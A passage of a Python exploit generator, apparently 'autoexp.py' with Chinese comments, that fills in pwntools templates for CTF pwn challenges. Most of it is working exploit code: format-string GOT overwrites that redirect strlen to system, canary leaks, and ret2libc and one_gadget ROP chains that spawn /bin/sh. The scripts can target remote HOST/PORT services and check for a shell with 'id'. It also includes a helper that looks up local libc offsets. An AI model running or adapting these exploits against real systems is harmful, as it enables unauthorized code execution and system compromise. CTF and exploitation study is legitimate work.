            log.failure("泄漏失败：没读到 puts 地址")
            sys.exit(1)
        libc.address = leak - libc.sym["puts"]
        binsh = next(libc.search(b"/bin/sh"))
        io.sendline(flat({{OFFSET: [RET] * (1 - (ok[0] & 1))
                                 + [POP_RDI, binsh, libc.sym["system"]]}}))
        io.interactive()
    elif os.environ.get("CHECK"):
        r = check()
        if r is not None:
            print("[CHECK-OK]")
        sys.exit(0 if r is not None else 1)
    else:
        ok = check()
        if not ok:
            log.failure("没有匹配到可用的本地 libc")
            sys.exit(1)
'''


FMT_LIBC32_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：32 位格式化字符串 + libc 泄漏 + GOT 覆写 | 架构：i386
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 流程：%N$s 泄漏 printf@got -> 算 libc -> 两次 %hn 把 strlen@got 写成 system
# 不要改 printf：提示符也会变成 system；改 strlen 后输入 ";cmd" 即可
# 注意：32 位 GOT 地址（0x0804xxxx）不含空字节，sprintf 不会截断
from pwn import *
import os, re, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
LIBC = os.environ.get("LIBC", {libc_rel!r})
GOT_SYM = {got_sym!r}          # 用来泄漏的 GOT（通常 printf）
WRITE_GOT_SYM = {write_got_sym!r}  # 要改写的 GOT（通常 strlen）
TARGET_SYM = {target_sym!r}    # 写进去的函数（通常 system）
LEAK_IDX = int(os.environ.get("LEAK_IDX", {fmt_leak_idx!r}))
LEAK_PAD = int(os.environ.get("LEAK_PAD", {fmt_leak_pad!r}))
PREFIX = int(os.environ.get("PREFIX", {fmt_prefix!r}))   # "Repeater:" 长度
FMT_BASE = int(os.environ.get("FMT_BASE", {fmt_base!r}))  # 非 0: 直接用 fmtstr_payload
WRITE_SIZE = os.environ.get("WRITE_SIZE", {write_size!r})
NUMBWRITTEN = int(os.environ.get("NUMBWRITTEN", {numbwritten!r}))
PROMPT = os.environ.get("PROMPT", {fmt_prompt!r}).encode()
CMD = os.environ.get("CMD", {fmt_cmd!r})   # 程序有 alarm(3)，不能交互
SUCCESS = os.environ.get("SUCCESS", {success!r})
LOADER = os.environ.get("LOADER", {loader!r})
LIBDIR = os.environ.get("LIBDIR", {libdir!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
libc = ELF(LIBC, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")
GOT = elf.got[GOT_SYM]
WRITE_GOT = elf.got[WRITE_GOT_SYM]
LEAK_OFF = libc.sym[GOT_SYM]

def start():
    if HOST:
        return remote(HOST, PORT)
    bin_abs = os.path.abspath(BIN)
    cwd = os.path.dirname(bin_abs)
    loader_abs = os.path.abspath(LOADER) if LOADER else ""
    libdir_abs = os.path.abspath(LIBDIR) if LIBDIR else ""
    if loader_abs:
        return process([loader_abs, "--library-path", libdir_abs, bin_abs], cwd=cwd)
    return process(bin_abs, cwd=cwd)

def leak(io):
    if PROMPT:
        io.recvuntil(PROMPT, timeout=3)
    io.sendline(f"%{{LEAK_IDX}}$s".encode().ljust(LEAK_PAD, b" ") + p32(GOT))
    data = io.recv(timeout=2)
    # 按 PREFIX 长度切掉程序输出的前缀（如 "Repeater:"），不要写死前缀文本
    head = data.lstrip(b"\n")
    seg = head[PREFIX:].lstrip(b"\n") if len(head) >= PREFIX else b""
    if len(seg) < 4:
        return None, None
    leakv = u32(seg[:4])
    base = leakv - LEAK_OFF
    if (base & 0xfff) or ((LEAK_OFF & 0xfff) != (leakv & 0xfff)):
        return leakv, None
    return leakv, base

def attempt():
    try:
        io = start()
        leakv, base = leak(io)
        if base is None:
            io.close(); return False
        libc.address = base
        target = libc.sym[TARGET_SYM]
        log.info(f"leak = {{hex(leakv)}} base = {{hex(base)}} target = {{hex(target)}}")
        lo, hi = target & 0xffff, (target >> 16) & 0xffff
        if FMT_BASE:
            payload = fmtstr_payload(FMT_BASE, {{WRITE_GOT: target}},
                                     write_size=WRITE_SIZE, numbwritten=NUMBWRITTEN)
            io.sendline(payload)
            if PROMPT:
                io.recvuntil(PROMPT, timeout=10)
            io.sendline((b";" if PREFIX else b"") + CMD.encode())
            out = io.recvall(timeout=3)
            return (b"uid=" in out
                    or bool(re.search(rb"(?:flag|CTF|ctfshow|DASCTF)\{{[A-Za-z0-9_!:-]+\}}", out))
                    or (SUCCESS and SUCCESS.encode() in out))
        variants = []
        if lo >= PREFIX and hi >= lo:
            variants.append((lo, hi, [WRITE_GOT, WRITE_GOT + 2]))
        if hi >= PREFIX and lo >= hi:
            variants.append((hi, lo, [WRITE_GOT + 2, WRITE_GOT]))
        for v1, v2, addrs in variants:
            c1, c2 = v1 - PREFIX, v2 - v1
            for idx in range(9, 40):
                f = f"%{{c1}}c%{{idx}}$hn%{{c2}}c%{{idx + 1}}$hn".encode()
                off = len(f)
                off += (1 - off) % 4          # 必须落在 4k+1
                req = 8 + (off - 1) // 4
                if req != idx:
                    continue
                payload = f.ljust(off, b" ") + p32(addrs[0]) + p32(addrs[1])
                io.sendline(payload)
                # 先把 %c 产出的大量空格读干净，直到下一次提示
                if PROMPT:
                    io.recvuntil(PROMPT, timeout=10)
                # alarm(3)：直接执行命令，不切交互
                io.sendline((b";" if PREFIX else b"") + CMD.encode())
                out = io.recvall(timeout=3)
                return (b"uid=" in out
                        or bool(re.search(rb"(?:flag|CTF|ctfshow|DASCTF)\{{[A-Za-z0-9_!:-]+\}}", out))
                        or (SUCCESS and SUCCESS.encode() in out))
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        return False
    return False

def check():
    for i in range(3):
        ok = attempt()
        print(f"[{{'OK' if ok else '--'}}] fmt-libc32 try={{i}}")
        if ok:
            return True
    return False

if __name__ == "__main__":
    if elf.bits != 32:
        log.failure("fmt-libc32 只支持 32 位")
        sys.exit(1)
    if HOST:
        io = start(); leakv, base = leak(io)
        assert base, "泄漏失败"
        log.info(f"base = {{hex(base)}}（远程交互请手工改 GOT 写）")
        io.interactive()
    elif os.environ.get("CHECK"):
        ok = check()
        if ok:
            print("[CHECK-OK]")
        sys.exit(0 if ok else 1)
    elif not check():
        log.failure("fmt-libc32 失败：检查 LEAK_IDX / LEAK_PAD / LIBC")
        sys.exit(1)
'''


CANARY_RET2LIBC_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：Canary 泄漏 + ret2libc | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 流程：gift 里 %N$p 泄漏 canary -> vuln 溢出泄漏 puts -> 回到 main
#       -> 第二次 gift/vuln -> system("/bin/sh")
from pwn import *
import itertools
import os, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
LIBC = os.environ.get("LIBC", {libc_rel!r})
PADDING = int(os.environ.get("PADDING", {padding!r}))      # buf -> canary
LEAK_IDX = int(os.environ.get("LEAK_IDX", {leak_idx!r}))   # 0 = 自动试
GIFT_PROMPT = os.environ.get("GIFT_PROMPT", {gift_prompt!r}).encode()
VULN_PROMPT = os.environ.get("VULN_PROMPT", {vuln_prompt!r}).encode()
MAIN = {main!r}
SUCCESS = os.environ.get("SUCCESS", {success!r})
LOADER = os.environ.get("LOADER", {loader!r})
LIBDIR = os.environ.get("LIBDIR", {libdir!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
libc = ELF(LIBC, checksec=False)
PUTS_OFF = libc.sym["puts"]
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

rop = ROP(elf)
def _g(seq):
    r = rop.find_gadget(seq)
    return r[0] if r else None
POP_RDI = _g(["pop rdi", "ret"])
RET = _g(["ret"])
if POP_RDI is None:
    log.failure("ret2libc: 二进制内没有 pop rdi; ret；stage1 依赖它，"
                "此时还没有 libc 基址，不能改用 libc gadget。请改 --mode ret2csu/srop 或手工")
    sys.exit(2)
if RET is None:
    log.failure("ret2libc: 二进制内没有 ret gadget，无法做栈对齐")
    sys.exit(2)

PRE_WAIT = {pre_wait!r}
PRE_SEND = {pre_send!r}

def _b(x):
    return x.encode().decode("unicode_escape").encode("latin1")

def prelude(io):
    for w, s in zip_longest(PRE_WAIT, PRE_SEND, fillvalue=""):
        if w:
            io.recvuntil(_b(w), timeout=5)
        if s:
            io.send(_b(s))
PUTS_PLT = elf.plt["puts"]
PUTS_GOT = elf.got["puts"]

def start():
    if HOST:
        return remote(HOST, PORT)
    if LOADER:
        return process([LOADER, "--library-path", LIBDIR, os.path.abspath(BIN)])
    return process(BIN)

def leak_canary(io, idx):
    if GIFT_PROMPT:
        io.recvuntil(GIFT_PROMPT, timeout=3)
    io.sendline(f"%{{idx}}$p".encode())
    return int(io.recvline(timeout=2).strip(), 16)

def stage1(canary, a1):
    chain = [RET] * a1 + [POP_RDI, PUTS_GOT, PUTS_PLT, elf.sym[MAIN]]
    return b"A" * PADDING + p64(canary) + b"B" * 8 + flat(chain)

def stage2(canary, a2, libc_base):
    libc.address = libc_base
    binsh = next(libc.search(b"/bin/sh"))
    chain = [RET] * a2 + [POP_RDI, binsh, libc.sym["system"]]
    return b"A" * PADDING + p64(canary) + b"B" * 8 + flat(chain)

def attempt(idx, a1, a2):
    try:
        io = start()
        prelude(io)
        canary = leak_canary(io, idx)
        if VULN_PROMPT:
            io.recvuntil(VULN_PROMPT, timeout=3)
        io.sendline(stage1(canary, a1))
        raw = io.recv(6, timeout=3)
        leak = u64(raw.ljust(8, b"\x00"))
        base = leak - PUTS_OFF
        if (base & 0xfff) or ((PUTS_OFF & 0xfff) != (leak & 0xfff)):
            io.close(); return False
        log.info(f"leak = {{hex(leak)}} base = {{hex(base)}}")
        if GIFT_PROMPT:
            io.recvuntil(GIFT_PROMPT, timeout=3)
        io.sendline(f"%{{idx}}$p".encode())
        io.recvline(timeout=2)
        if VULN_PROMPT:
            io.recvuntil(VULN_PROMPT, timeout=3)
        io.sendline(stage2(canary, a2, base))
        sleep(0.5)
        io.sendline(b"echo __PWNED__; id; exit")
        out = io.recvall(timeout=3)
        return b"__PWNED__" in out or (SUCCESS and SUCCESS.encode() in out)
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        return False

def check():
    idxs = [LEAK_IDX] if LEAK_IDX else [7, 11, 13, 39, 40, 41] + list(range(1, 21))
    for idx in idxs:
        for a1 in (0, 1):
            for a2 in (0, 1, 2):
                ok = attempt(idx, a1, a2)
                print(f"[{{'OK' if ok else '--'}}] idx={{idx}} a1={{a1}} a2={{a2}}")
                if ok:
                    return idx, a1, a2
    return None

if __name__ == "__main__":
    if elf.pie:
        log.warning("PIE：本模板只处理非 PIE")
    r = check()
    if r is None:
        log.failure("canary-ret2libc 失败：检查 PADDING / LEAK_IDX / LIBC")
        sys.exit(1)
    if os.environ.get("CHECK"):
        print("[CHECK-OK]")
        sys.exit(0)
    io = start()
    canary = leak_canary(io, r[0])
    if VULN_PROMPT: io.recvuntil(VULN_PROMPT, timeout=3)
    io.sendline(stage1(canary, r[1]))
    raw = io.recv(6, timeout=3)
    base = u64(raw.ljust(8, b"\x00")) - PUTS_OFF
    if GIFT_PROMPT: io.recvuntil(GIFT_PROMPT, timeout=3)
    io.sendline(f"%{{r[0]}}$p".encode()); io.recvline(timeout=2)
    if VULN_PROMPT: io.recvuntil(VULN_PROMPT, timeout=3)
    io.sendline(stage2(canary, r[2], base))
    io.interactive()
'''


RET2LIBC32_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：ret2libc-32（i386 cdecl） | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 链形状：pad + [ret]*align + 泄漏函数(PLT) + 返回地址 + 参数...
#         pad + [ret]*align + system + 返回地址 + "/bin/sh"
from pwn import *
import os, sys

BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
LIBC = os.environ.get("LIBC", {libc_rel!r})
OFFSET = int(os.environ.get("PADDING", {padding!r}))
MAIN = {main!r}
LEAK_SYM = {leak_sym!r}
LEAK_ARGS = {leak_args!r}
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
LOADER = os.environ.get("LOADER", {loader!r})
LIBDIR = os.environ.get("LIBDIR", {libdir!r})
ALIGN = int(os.environ.get("ALIGN", {align!r}))       # ret 数量：0/1/2（HOST 两阶段共用）

context.binary = elf = ELF(BIN, checksec=False)
libc = ELF(LIBC, checksec=False)
LEAK_OFF = libc.sym[LEAK_SYM]
LEAK_PLT = elf.plt[LEAK_SYM]
LEAK_GOT = elf.got[LEAK_SYM]
_ret = ROP(elf).find_gadget(["ret"])
if not _ret:
    log.failure("ret2libc-32: 二进制内没有 ret gadget，无法做栈对齐")
    sys.exit(2)
RET = _ret[0]
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")


def start():
    if HOST:
        return remote(HOST, PORT)
    if LOADER:
        return process([LOADER, "--library-path", LIBDIR, os.path.abspath(BIN)])
    return process(BIN)


def stage_leak(align):
    args = [LEAK_GOT if a == "GOT" else a for a in LEAK_ARGS]
    words = [LEAK_PLT, elf.sym[MAIN]] + args
    return flat({{OFFSET: [RET] * align + words}})


def read_leak(io):
    """泄漏可能是裸 4 字节、也可能夹在 banner 里；按字节窗口扫，不做行假设。"""
    buf = b""
    deadline = time.time() + 4
    while time.time() < deadline:
        try:
            chunk = io.recv(128, timeout=0.4)
        except EOFError:
            break
        if not chunk:
            continue
        buf += chunk
        for i in range(0, len(buf) - 3):
            v = u32(buf[i:i + 4])
            if v >= 0xF0000000 and ((v - LEAK_OFF) & 0xfff) == 0:
                return v
    return None


def stage_shell(leak, align):
    libc.address = leak - LEAK_OFF
    binsh = next(libc.search(b"/bin/sh"))
    return flat({{OFFSET: [RET] * align + [libc.sym["system"], 0xdeadbeef, binsh]}})


def attempt(a1, a2):
    try:
        io = start()
        io.sendline(stage_leak(a1))
        leak = read_leak(io)
        if not leak:
            io.close()
            return False
        log.info(f"leak = {{hex(leak)}} base = {{hex(leak - LEAK_OFF)}}")
        io.sendline(stage_shell(leak, a2))
        sleep(0.4)
        io.sendline(b"echo __PWNED__; id; exit")
        ok = b"__PWNED__" in io.recvall(timeout=3)
        io.close()
        return ok
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        return False


def check():
    for a1 in (0, 1, 2):
        for a2 in (0, 1, 2):
            if attempt(a1, a2):
                print(f"[OK] align={{a1}}/{{a2}}")
                return (a1, a2)
    print("[--] i386 ret2libc 0/1/2 对齐都失败：检查 PADDING / 泄漏符号 / LIBC")
    return None


def deliver(aligns):
    """用已验证的对齐组合重新打一次并交交互（HOST 与本地共用）。"""
    a1, a2 = aligns
    io = start()
    io.sendline(stage_leak(a1))
    leak = read_leak(io)
    assert leak, "泄漏无效"
    io.sendline(stage_shell(leak, a2))
    return io


if __name__ == "__main__":
    if HOST:
        # 远程只开一次连接：直接用 ALIGN 打两阶段（先本地 CHECK 找到能用
        # 的对齐，再用 ALIGN=<a1> 远程打；不要让 check() 远程试 9 次）
        io = deliver((ALIGN, ALIGN))
        io.interactive()
    elif os.environ.get("CHECK"):
        r = check()
        if r is not None:
            print("[CHECK-OK]")
        sys.exit(0 if r is not None else 1)
    else:
        r = check()
        if r is None:
            log.failure("0/1/2 对齐都失败：确认 LIBC 版本和 OFFSET")
            sys.exit(1)
        io = deliver(r)
        io.interactive()
'''

RET2LIBC_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：ret2libc（泄漏 -> 二阶段） | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS，远程单独验证）
# 思路：puts(puts@got) 泄漏 libc 基址 -> 返回 main 再打一次 -> system("/bin/sh")
# 阶段：recon -> offset -> address(leak) -> primitive(ROP 读写) -> target
from pwn import *
import itertools
import os, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
LIBC = os.environ.get("LIBC", {libc_rel!r})
OFFSET = int(os.environ.get("PADDING", {padding!r}))
MAIN = {main!r}
ALIGN = int(os.environ.get("ALIGN", {align!r}))
ONE_GADGETS = {one_gadgets!r}          # 正常 pop_rdi 链失败时逐个试
FORCE_OG = int(os.environ.get("FORCE_OG", "0"))
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
LOADER = os.environ.get("LOADER", {loader!r})
LIBDIR = os.environ.get("LIBDIR", {libdir!r})
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
libc = ELF(LIBC, checksec=False)
PUTS_OFF = libc.sym["puts"]
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

rop = ROP(elf)
def _g(seq):
    r = rop.find_gadget(seq)
    return r[0] if r else None
POP_RDI = _g(["pop rdi", "ret"])
RET = _g(["ret"])
if POP_RDI is None:
    log.failure("ret2libc: 二进制内没有 pop rdi; ret；stage1 依赖它，"
                "此时还没有 libc 基址，不能改用 libc gadget。请改 --mode ret2csu/srop 或手工")
    sys.exit(2)
if RET is None:
    log.failure("ret2libc: 二进制内没有 ret gadget，无法做栈对齐")
    sys.exit(2)

PRE_WAIT = {pre_wait!r}
PRE_SEND = {pre_send!r}

def _b(x):
    return x.encode().decode("unicode_escape").encode("latin1")

def prelude(io):
    for w, s in zip_longest(PRE_WAIT, PRE_SEND, fillvalue=""):
        if w:
            io.recvuntil(_b(w), timeout=5)
        if s:
            io.send(_b(s))
PUTS_PLT = elf.plt["puts"]
PUTS_GOT = elf.got["puts"]

def start():
    if HOST:
        return remote(HOST, PORT)
    if LOADER:
        return process([LOADER, "--library-path", LIBDIR, os.path.abspath(BIN)])
    return process(BIN)

def leak_stage(align):
    chain = [POP_RDI, PUTS_GOT, PUTS_PLT, elf.sym[MAIN]]
    return flat({{OFFSET: [RET] * align + chain}})

def read_leak(io):
    want = 6 if elf.bits == 64 else 4
    for _ in range(30):
        try:
            line = io.recvline(timeout=2)
        except EOFError:
            return None
        if not line:
            return None
        data = line.rstrip(b"\r\n")
        if len(data) >= want:
            data = data[-want:]
            v = u64(data.ljust(8, b"\x00")) if elf.bits == 64 else u32(data)
            if v > 0x10000 and ((v - PUTS_OFF) & 0xfff) == 0:
                return v
    return None

def leak_is_sane(leak):
    # 地址泄露阶段的自检：基址必须页对齐，低 12 位与 puts 偏移一致
    base = leak - PUTS_OFF
    ok = (base & 0xfff) == 0 and (leak & 0xfff) == (PUTS_OFF & 0xfff)
    log.info(f"leak = {{hex(leak)}}  base = {{hex(base)}}  sane = {{ok}}")
    return ok

def shell_stage(leak, align):
    libc.address = leak - PUTS_OFF
    binsh = next(libc.search(b"/bin/sh"))
    chain = [POP_RDI, binsh, libc.sym["system"]]
    return flat({{OFFSET: [RET] * align + chain}})

def attempt_normal(align):
    try:
        io = start()
        prelude(io)
        io.sendline(leak_stage(align))
        leak = read_leak(io)
        if not leak or not leak_is_sane(leak):
            return False
        io.sendline(shell_stage(leak, 1 - (align & 1)))
        sleep(0.5)
        io.sendline(b"echo __PWNED__; id; exit")
        return b"__PWNED__" in io.recvall(timeout=3)
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        return False

def attempt_og(off, align):
    # one_gadget 回退：正常 pop_rdi/system 链失败时逐个试
    try:
        io = start()
        prelude(io)
        io.sendline(leak_stage(align))
        leak = read_leak(io)
        if not leak or not leak_is_sane(leak):
            return False
        libc.address = leak - PUTS_OFF
        cand = libc.address + off
        log.info(f"one_gadget {{hex(cand)}}")
        io.sendline(flat({{OFFSET: [RET] * align + [cand]}}))
        sleep(0.5)
        io.sendline(b"echo __PWNED__; id; exit")
        return b"__PWNED__" in io.recvall(timeout=3)
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        return False

def attempt(align):
    if not FORCE_OG and attempt_normal(align):
        return True
    for off in ONE_GADGETS:
        if attempt_og(off, align):
            return True
    return False

def check():
    for a in (0, 1, 2):
        ok = attempt(a)
        print(f"[{{'OK' if ok else '--'}}] align={{a}} (shell={{1 - (a & 1)}})")
        if ok:
            return a
    return None

if __name__ == "__main__":
    if elf.pie:
        log.warning("PIE：elf 基址仍需额外泄漏；本模板只处理 libc 泄漏")
    if HOST:
        io = start()
        io.sendline(leak_stage(ALIGN))
        leak = read_leak(io)
        assert leak and leak_is_sane(leak), "泄漏无效"
        io.sendline(shell_stage(leak, 1 - (ALIGN & 1)))
        io.interactive()
    elif os.environ.get("CHECK"):
        r = check()
        if r is not None:
            print("[CHECK-OK]")
        sys.exit(0 if r is not None else 1)
    else:
        a = check()
        if a is None:
            log.failure("0/1/2 都没打通：确认 LIBC 版本和 OFFSET")
            sys.exit(1)
        io = start()
        io.sendline(leak_stage(a))
        leak = read_leak(io)
        io.sendline(shell_stage(leak, 1 - (a & 1)))
        io.interactive()
'''


RET2ONE_GADGET_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：ret2one_gadget（泄漏 -> one_gadget 直跳） | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS，远程单独验证）
# 思路：puts(puts@got) 泄漏 libc 基址 -> 逐个试 one_gadget 偏移 -> 直跳 execve("/bin/sh")
# 阶段：recon -> offset -> address(leak) -> primitive(ROP 读写) -> target
# 注意：one_gadget 有约束条件（如 [r15]==NULL、rsp 对齐），不满足时会失败；
#       每个偏移的约束写在 OG_CONSTRAINTS 里，attempt 日志会打印出来（只打印，不做预判）
from pwn import *
import itertools
import os, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
OG_CANDIDATES = {og_candidates!r}   # [(libc 路径, [偏移...], {{偏移: 约束}})]，按 one_gadget 推荐顺序
OFFSET = int(os.environ.get("PADDING", {padding!r}))
MAIN = {main!r}
ALIGN = int(os.environ.get("ALIGN", {align!r}))
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
LOADER = os.environ.get("LOADER", {loader!r})
LIBDIR = os.environ.get("LIBDIR", {libdir!r})
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

rop = ROP(elf)
def _g(seq):
    r = rop.find_gadget(seq)
    return r[0] if r else None
POP_RDI = _g(["pop rdi", "ret"])
RET = _g(["ret"])
if POP_RDI is None:
    log.failure("ret2one_gadget: 二进制内没有 pop rdi; ret；stage1 的 puts(puts@got) 依赖它，"
                "此时还没有 libc 基址，不能改用 libc gadget。请改 --mode ret2csu/srop 或手工")
    sys.exit(2)
if RET is None:
    log.failure("ret2one_gadget: 二进制内没有 ret gadget，无法做栈对齐")
    sys.exit(2)

PRE_WAIT = {pre_wait!r}
PRE_SEND = {pre_send!r}

def _b(x):
    return x.encode().decode("unicode_escape").encode("latin1")

def prelude(io):
    for w, s in zip_longest(PRE_WAIT, PRE_SEND, fillvalue=""):
        if w:
            io.recvuntil(_b(w), timeout=5)
        if s:
            io.send(_b(s))
PUTS_PLT = elf.plt["puts"]
PUTS_GOT = elf.got["puts"]

def start():
    if HOST:
        return remote(HOST, PORT)
    if LOADER:
        return process([LOADER, "--library-path", LIBDIR, os.path.abspath(BIN)])
    return process(BIN)

def leak_stage(align):
    chain = [POP_RDI, PUTS_GOT, PUTS_PLT, elf.sym[MAIN]]
    return flat({{OFFSET: [RET] * align + chain}})

def read_leak(io, puts_off):
    want = 6 if elf.bits == 64 else 4
    for _ in range(30):
        try:
            line = io.recvline(timeout=2)
        except EOFError:
            return None
        if not line:
            return None
        data = line.rstrip(b"\r\n")
        if len(data) >= want:
            data = data[-want:]
            v = u64(data.ljust(8, b"\x00")) if elf.bits == 64 else u32(data)
            if v > 0x10000 and ((v - puts_off) & 0xfff) == 0:
                return v
    return None

def attempt_og(align, path, og, constraints):
    # 泄漏 puts 算基址，再直跳 libc_base + one_gadget；约束只打印，不做预判
    try:
        libc = ELF(path, checksec=False)
        off = libc.sym.get("puts")
        if not off:
            return False
        io = start()
        prelude(io)
        io.sendline(leak_stage(align))
        leak = read_leak(io, off)
        if not leak:
            return False
        base = leak - off
        if (base & 0xfff) or ((off & 0xfff) != (leak & 0xfff)):
            return False
        cand = base + og
        log.info(f"one_gadget {{hex(cand)}} 约束: {{constraints.get(og) or '-'}}")
        io.sendline(flat({{OFFSET: [RET] * align + [cand]}}))
        sleep(0.5)
        io.sendline(b"echo __PWNED__; id; exit")
        return b"__PWNED__" in io.recvall(timeout=3)
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        return False

def check():
    for a in (0, 1, 2):
        for path, offsets, constraints in OG_CANDIDATES:
            for og in offsets:
                ok = attempt_og(a, path, og, constraints)
                print(f"[{{'OK' if ok else '--'}}] align={{a}} libc={{path}} og={{hex(og)}}")
                if ok:
                    return a, path, og
    return None

def deliver(a, path, og):
    # CHECK 通过后重发一次完整 exploit，返回交互 io；泄漏失败返回 None
    io = start()
    prelude(io)
    io.sendline(leak_stage(a))
    libc = ELF(path, checksec=False)
    leak = read_leak(io, libc.sym["puts"])
    if not leak:
        return None
    io.sendline(flat({{OFFSET: [RET] * a + [leak - libc.sym["puts"] + og]}}))
    return io

if __name__ == "__main__":
    if elf.pie:
        log.warning("PIE：elf 基址仍需额外泄漏；本模板只处理 libc 泄漏")
    if HOST:
        r = check()
        if r is None:
            log.failure("远程没打通：确认 LIBC 版本和 OFFSET")
            sys.exit(1)
        io = deliver(*r)
        if io is None:
            log.failure("远程泄漏失败：没读到 puts 地址")
            sys.exit(1)
        io.interactive()
    elif os.environ.get("CHECK"):
        r = check()
        if r is not None:
            print("[CHECK-OK]")
        sys.exit(0 if r is not None else 1)
    else:
        r = check()
        if r is None:
            log.failure("0/1/2 × 全部 one_gadget 都没打通：确认 LIBC 版本和 OFFSET")
            sys.exit(1)
        io = deliver(*r)
        if io is None:
            log.failure("泄漏失败：没读到 puts 地址")
            sys.exit(1)
        io.interactive()
'''


def run_check(out, binary):
    env = dict(os.environ, CHECK="1")
    try:
        r = subprocess.run([sys.executable, out, binary], env=env,
                           capture_output=True, text=True, timeout=180)
    except subprocess.TimeoutExpired:
        return False, "CHECK 超时"
    text = r.stdout + r.stderr
    # 只认行首的专用标记 [CHECK-OK]：目标程序自身的 "[OK]" 输出不再算通过
    ok = re.search(r"(?m)^\[CHECK-OK\]", text) is not None
    return ok, text



LIBC_DB_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "libc-offsets.json")
LIBC_SEARCH_GLOBS = [
    os.path.expanduser("~/tools/libc-candidates/*"),
    "/mnt/work-host/题型/libc/*/*/libc.so.6",
    "/mnt/work-host/题型/libc/*/*/lib/*.so.6",
]


def _libc_db_entries():
    with open(LIBC_DB_PATH, encoding="utf-8") as f:
        return json.load(f)["entries"]


def _libc_file_syms(path):
    try:
        l = ELF(path, checksec=False)
        if "puts" not in l.sym or "system" not in l.sym:
            return None
        binsh = next(l.search(b"/bin/sh"), None)
        if binsh is None:
            return None
        return {"puts": l.sym["puts"], "system": l.sym["system"], "binsh": binsh}
    except Exception:
        return None


def resolve_libc_ver(pattern, bits):
    """按版本关键字从 libc-offsets.json 选一个本地 libc 文件。"""
    arch = "amd64" if bits == 64 else "i386"
    entries = [e for e in _libc_db_entries()
               if pattern.lower() in e["id"].lower() and e.get("arch") == arch]
    if not entries:
        sys.exit(f"[-] libc 库里没有匹配 {pattern!r} 的 {arch} 条目（libc_ver.py list 看全部）")
    triples = {}
    for e in entries:
        key = (int(e["puts"], 16), int(e["system"], 16), int(e["binsh"], 16))
        triples.setdefault(key, []).append(e["id"])
    if len(triples) > 1:
        names = "; ".join(ids[0] for ids in triples.values())
        sys.exit(f"[-] {pattern!r} 命中多个不同构建：{names}；请写更完整的版本")
    key = next(iter(triples))
    want = dict(zip(("puts", "system", "binsh"), key))
    seen = set()
    for g in LIBC_SEARCH_GLOBS:
        for path in glob.glob(g):
            rp = os.path.realpath(path)
            if rp in seen:
                continue
            seen.add(rp)
            syms = _libc_file_syms(path)
            if not syms:
                continue
            if all(syms[k] == want[k] for k in want):
                print(f"[*] libc-ver={pattern} -> {path} ({triples[key][0]})")
                return path
    sys.exit(f"[-] 条目 {triples[key][0]} 命中，但本地没有 puts/system/binsh 匹配的文件；请用 --libc 指定")


def pick_leak32(elf):
    """32 位 ret2libc：挑一个同时有 PLT/GOT 的函数做泄漏。"""
    for sym in ("puts", "write", "printf", "read"):
        if sym in (elf.plt or {}) and sym in (elf.got or {}):
            args = [1, "GOT", 4] if sym == "write" else ["GOT"]
            return sym, args
    sys.exit("[-] 32 位 ret2libc: 找不到 puts/write/printf/read 做泄漏")


def main():
    ap = argparse.ArgumentParser(description="生成无硬编码地址的 pwn 脚本")
    ap.add_argument("binary")
    ap.add_argument("--libc", nargs="?", const="auto",
                    help="libc 路径；写 auto 或省略时扫描本地 libc 库")
    ap.add_argument("--libc-ver", default="",
                    help="按版本从 libc-offsets.json 选 libc（如 2.31-0ubuntu9.9）")
    ap.add_argument("--padding", type=int)
    ap.add_argument("--auto-pad", action="store_true")
    ap.add_argument("--symbol")
    ap.add_argument("--return-sym", default="main",
                    help="ret2libc: 泄漏后返回的符号（默认 main；可用 repeater）")
    ap.add_argument("--mode", choices=["auto", "ret2win", "ret2libc", "ret2one_gadget", "ret2csu", "srop",
